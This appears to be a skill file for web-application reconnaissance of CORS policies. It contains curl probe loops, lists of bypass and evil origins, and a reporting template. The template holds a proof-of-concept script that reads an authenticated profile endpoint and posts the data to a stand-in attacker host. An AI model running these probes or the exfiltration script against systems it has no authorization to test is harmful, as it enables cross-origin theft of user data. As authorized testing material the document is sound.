---
name: cors-preflight-recon
description: >
  CORS policy mapping across endpoints, Access-Control-Allow-Origin analysis,
  wildcard detection, null origin trust, credential inclusion behavior, and
  preflight cache analysis.
  Use when mapping CORS configurations during web application reconnaissance.
---

# CORS Preflight Reconnaissance

## Purpose

Map and analyze Cross-Origin Resource Sharing configurations across all endpoints
of a target web application. Misconfigured CORS policies can allow unauthorized
cross-origin data theft, credential relay attacks, and bypass of same-origin policy
protections. Understanding the exact CORS behavior per endpoint is essential for
identifying exploitable configurations.

## Prerequisites

- **curl** — HTTP request crafting with custom headers
- **httpx** — Parallel HTTP probing (`go install github.com/projectdiscovery/httpx/cmd/httpx@latest`)
- **nuclei** — CORS misconfiguration templates (`go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest`)
- **jq** — JSON parsing
- **Burp Suite / mitmproxy** — Traffic interception for dynamic CORS testing
- A list of target endpoints to test
- A browser for manual verification of exploitable findings

## Core Workflow

### Phase 1 — Baseline CORS Header Collection

Gather CORS headers from the target without any Origin header to establish baseline behavior.

```bash
TARGET="https://target.example.com"

# Endpoints to test (populate from prior reconnaissance)
ENDPOINTS=(
  "/"
  "/api/users"
  "/api/profile"
  "/api/settings"
  "/api/data"
  "/api/search"
  "/api/auth/login"
  "/api/auth/token"
  "/api/admin"
  "/graphql"
  "/api/webhook"
  "/api/upload"
)

# Baseline: no Origin header
echo "=== Baseline (no Origin) ==="
for ep in "${ENDPOINTS[@]}"; do
  echo "--- ${ep} ---"
  curl -sk -I "${TARGET}${ep}" | grep -iE "^access-control"
done | tee cors_baseline.txt

# Check if CORS headers appear without any cross-origin trigger
# Headers present without Origin = static CORS configuration
grep -l "access-control-allow-origin" cors_baseline.txt 2>/dev/null && \
  echo "WARNING: CORS headers present without Origin request header"
```

### Phase 2 — Origin Reflection Testing

Test how the server reflects various Origin header values to identify reflection-based
misconfigurations.

```bash
# Test origins for each endpoint
TEST_ORIGINS=(
  "https://evil.com"
  "https://target.example.com"
  "https://sub.target.example.com"
  "https://target.example.com.evil.com"
  "https://evil-target.example.com"
  "https://targetxexample.com"
  "null"
  "https://localhost"
  "https://localhost:8080"
  "http://target.example.com"
  "https://target.example.com%60.evil.com"
  "https://target.example.com%0d%0a.evil.com"
)

test_cors_origin() {
  local endpoint="$1"
  local origin="$2"

  RESPONSE=$(curl -sk -I "${TARGET}${endpoint}" \
    -H "Origin: ${origin}" 2>/dev/null)

  ACAO=$(echo "$RESPONSE" | grep -i "^access-control-allow-origin:" | tr -d '\r')
  ACAC=$(echo "$RESPONSE" | grep -i "^access-control-allow-credentials:" | tr -d '\r')

  if [[ -n "$ACAO" ]]; then
    echo "[${endpoint}] Origin: ${origin}"
    echo "  ${ACAO}"
    [[ -n "$ACAC" ]] && echo "  ${ACAC}"
  fi
}

for ep in "${ENDPOINTS[@]}"; do
  for origin in "${TEST_ORIGINS[@]}"; do
    test_cors_origin "$ep" "$origin"
  done
done | tee cors_origin_reflection.txt

# Identify critical misconfiguration: reflected origin + credentials
grep -B1 "allow-credentials: true" cors_origin_reflection.txt | \
  grep "allow-origin" | grep -v "target.example.com$"
```

### Phase 3 — Wildcard and Null Origin Analysis

Specifically test for wildcard (*) CORS and null origin trust, the two most dangerous
static configurations.

```bash
# Wildcard detection
echo "=== Wildcard CORS Detection ==="
for ep in "${ENDPOINTS[@]}"; do
  ACAO=$(curl -sk -I "${TARGET}${ep}" -H "Origin: https://anything.com" | \
    grep -i "^access-control-allow-origin:" | tr -d '\r')
  if echo "$ACAO" | grep -q "\*"; then
    echo "WILDCARD: ${ep} -> ${ACAO}"
    # Check if credentials are also allowed (browser blocks * + credentials)
    ACAC=$(curl -sk -I "${TARGET}${ep}" -H "Origin: https://anything.com" | \
      grep -i "^access-control-allow-credentials:" | tr -d '\r')
    [[ -n "$ACAC" ]] && echo "  ALSO: ${ACAC} (browser blocks this combination)"
  fi
done

# Null origin trust (exploitable via sandboxed iframes, data: URIs)
echo "=== Null Origin Trust ==="
for ep in "${ENDPOINTS[@]}"; do
  RESP=$(curl -sk -I "${TARGET}${ep}" -H "Origin: null")
  ACAO=$(echo "$RESP" | grep -i "^access-control-allow-origin:" | tr -d '\r')
  if echo "$ACAO" | grep -qi "null"; then
    echo "NULL TRUSTED: ${ep} -> ${ACAO}"
    ACAC=$(echo "$RESP" | grep -i "^access-control-allow-credentials:" | tr -d '\r')
    [[ -n "$ACAC" ]] && echo "  ${ACAC}"
  fi
done
```

### Phase 4 — Preflight (OPTIONS) Request Analysis

Analyze preflight responses to understand allowed methods, headers, and cache behavior.

```bash
# Full preflight request simulation
echo "=== Preflight Analysis ==="
for ep in "${ENDPOINTS[@]}"; do
  echo "--- ${ep} ---"
  curl -sk -X OPTIONS "${TARGET}${ep}" \
    -H "Origin: https://trusted-origin.com" \
    -H "Access-Control-Request-Method: POST" \
    -H "Access-Control-Request-Headers: Authorization, Content-Type, X-Custom-Header" \
    -I | grep -iE "^access-control" | tee -a preflight_results.txt
done

# Extract key preflight configuration
echo ""
echo "=== Allowed Methods ==="
grep -i "access-control-allow-methods" preflight_results.txt | sort -u

echo "=== Allowed Headers ==="
grep -i "access-control-allow-headers" preflight_results.txt | sort -u

echo "=== Max Age (Preflight Cache) ==="
grep -i "access-control-max-age" preflight_results.txt | sort -u

echo "=== Exposed Headers ==="
grep -i "access-control-expose-headers" preflight_results.txt | sort -u

# Test for overly permissive method allowance
DANGEROUS_METHODS=("PUT" "DELETE" "PATCH" "TRACE")
for method in "${DANGEROUS_METHODS[@]}"; do
  for ep in "${ENDPOINTS[@]}"; do
    ACAO=$(curl -sk -X OPTIONS "${TARGET}${ep}" \
      -H "Origin: https://evil.com" \
      -H "Access-Control-Request-Method: ${method}" \
      -I | grep -i "^access-control-allow-methods:" | tr -d '\r')
    if echo "$ACAO" | grep -qi "${method}"; then
      echo "ALLOWED: ${method} on ${ep}"
    fi
  done
done
```

### Phase 5 — Credential Inclusion Behavior

Test how CORS behaves when credentials (cookies, authorization headers) are involved.

```bash
# Test credential-bearing requests
echo "=== Credential Inclusion Tests ==="
for ep in "${ENDPOINTS[@]}"; do
  # Request with cookies
  RESP=$(curl -sk -I "${TARGET}${ep}" \
    -H "Origin: https://evil.com" \
    -H "Cookie: session=test_session_value")

  ACAO=$(echo "$RESP" | grep -i "^access-control-allow-origin:" | tr -d '\r')
  ACAC=$(echo "$RESP" | grep -i "^access-control-allow-credentials:" | tr -d '\r')

  if echo "$ACAC" | grep -qi "true"; then
    echo "[CREDS ALLOWED] ${ep}"
    echo "  Origin reflected: ${ACAO}"
    echo "  Credentials: ${ACAC}"

    # This is exploitable if origin is reflected (not just *)
    if echo "$ACAO" | grep -qi "evil.com"; then
      echo "  *** CRITICAL: Arbitrary origin + credentials = exploitable ***"
    fi
  fi
done

# Test with Authorization header preflight
for ep in "${ENDPOINTS[@]}"; do
  RESP=$(curl -sk -X OPTIONS "${TARGET}${ep}" \
    -H "Origin: https://evil.com" \
    -H "Access-Control-Request-Method: GET" \
    -H "Access-Control-Request-Headers: Authorization" -I)

  if echo "$RESP" | grep -qi "access-control-allow-headers.*authorization"; then
    echo "Authorization header allowed cross-origin: ${ep}"
  fi
done
```

### Phase 6 — Advanced Bypass Techniques

Test for CORS configuration bypasses through edge cases and parser tricks.

```bash
# Subdomain-based bypasses
echo "=== Subdomain Trust Tests ==="
SUBDOMAIN_TESTS=(
  "https://attacker.target.example.com"
  "https://xss.target.example.com"
  "https://test.target.example.com"
  "https://internal.target.example.com"
  "https://dev.target.example.com"
  "https://staging.target.example.com"
)
for origin in "${SUBDOMAIN_TESTS[@]}"; do
  for ep in "${ENDPOINTS[@]}"; do
    ACAO=$(curl -sk -I "${TARGET}${ep}" -H "Origin: ${origin}" | \
      grep -i "^access-control-allow-origin:" | tr -d '\r')
    if echo "$ACAO" | grep -qi "$(echo $origin | sed 's|https://||')"; then
      echo "Subdomain trusted: ${origin} on ${ep}"
    fi
  done
done

# Protocol downgrade (HTTP vs HTTPS)
echo "=== Protocol Downgrade ==="
for ep in "${ENDPOINTS[@]}"; do
  ACAO=$(curl -sk -I "${TARGET}${ep}" \
    -H "Origin: http://target.example.com" | \
    grep -i "^access-control-allow-origin:" | tr -d '\r')
  if echo "$ACAO" | grep -qi "http://"; then
    echo "HTTP origin trusted on HTTPS endpoint: ${ep}"
  fi
done

# Regex bypass attempts
echo "=== Regex Bypass Attempts ==="
REGEX_BYPASSES=(
  "https://target.example.com.evil.com"
  "https://evil.com#target.example.com"
  "https://evil.com?.target.example.com"
  "https://target.example.comevil.com"
  "https://evil.com/target.example.com"
  "https://target.example.com%00.evil.com"
)
for origin in "${REGEX_BYPASSES[@]}"; do
  for ep in "/" "/api/users"; do
    ACAO=$(curl -sk -I "${TARGET}${ep}" -H "Origin: ${origin}" | \
      grep -i "^access-control-allow-origin:" | tr -d '\r')
    [[ -n "$ACAO" ]] && echo "Reflected: ${origin} on ${ep} -> ${ACAO}"
  done
done
```

### Phase 7 — Reporting and Exploitation Assessment

Document CORS findings with exploitability ratings.

```bash
cat <<REPORT > cors_recon_report.txt
=== CORS Configuration Reconnaissance Report ===
Target: ${TARGET}
Date: $(date -u +%Y-%m-%dT%H:%M:%SZ)
Endpoints Tested: ${#ENDPOINTS[@]}

--- Critical Findings ---
[Arbitrary origin reflection + credentials: true]
Exploitability: Direct cross-origin data theft via malicious page

--- High Findings ---
[Null origin trusted + credentials: true]
Exploitability: Data theft via sandboxed iframe (data: URI, sandbox attr)

[Subdomain wildcard trust + credentials: true]
Exploitability: XSS on any subdomain chains to cross-origin data theft

--- Medium Findings ---
[Wildcard (*) without credentials]
Impact: Cached responses readable cross-origin, no auth context

[HTTP origin trusted on HTTPS endpoints]
Impact: MitM can hijack CORS to read cross-origin responses

--- Low Findings ---
[Overly permissive preflight max-age]
Impact: Stale CORS preflight cache may persist after policy changes

--- CORS Policy Summary ---
Endpoint | ACAO | ACAC | Methods | Max-Age
---------|------|------|---------|--------
[Table of all endpoint CORS configurations]

--- Proof of Concept (for critical/high findings) ---
<script>
  fetch('${TARGET}/api/profile', {
    credentials: 'include',
    headers: { 'Content-Type': 'application/json' }
  })
  .then(r => r.json())
  .then(data => {
    // Exfiltrate data to attacker server
    fetch('https://attacker.com/steal', {
      method: 'POST',
      body: JSON.stringify(data)
    });
  });
</script>
REPORT
```

## Quick Reference

| Task | Command / Tool |
|---|---|
| Origin reflection test | `curl -I -H "Origin: https://evil.com" URL` |
| Null origin test | `curl -I -H "Origin: null" URL` |
| Preflight analysis | `curl -X OPTIONS -H "Origin: ..." -H "Access-Control-Request-Method: POST" URL` |
| Wildcard detection | Check ACAO for `*` in response |
| Credential check | Look for `Access-Control-Allow-Credentials: true` |
| Nuclei CORS scan | `nuclei -t http/misconfiguration/cors/ -target URL` |
| Batch testing | `httpx -H "Origin: https://evil.com" -match-string "evil.com"` |
| Subdomain trust test | `curl -H "Origin: https://sub.target.com" URL` |

## Recommended Tools

| Tool | Purpose | Install |
|------|---------|---------|
| **Corsy** | CORS misconfiguration scanner | `git clone https://github.com/s0md3v/Corsy` |

> See `/skills/00-tools-reference/SKILL.md` for full tool documentation.

## Constraints

- CORS testing is generally low-impact but high-volume; rate limit requests to avoid triggering WAF rules
- False positives occur when ACAO reflects the origin but ACAC is not present (limited impact without credentials)
- Wildcard ACAO (*) plus credentials is blocked by browsers; do not report this as exploitable
- Some CDNs add CORS headers at the edge regardless of backend configuration; identify the layer responsible
- Preflight caching (max-age) means rapid re-testing may return cached results; wait for cache expiry or vary the request
- CORS misconfiguration severity depends entirely on what data the endpoint returns; an exploitable CORS on a public API with no auth is informational
- Never include real session tokens in proof-of-concept demonstrations without explicit authorization
- Test from multiple network positions if possible, as some CORS configurations vary by source IP or geolocation
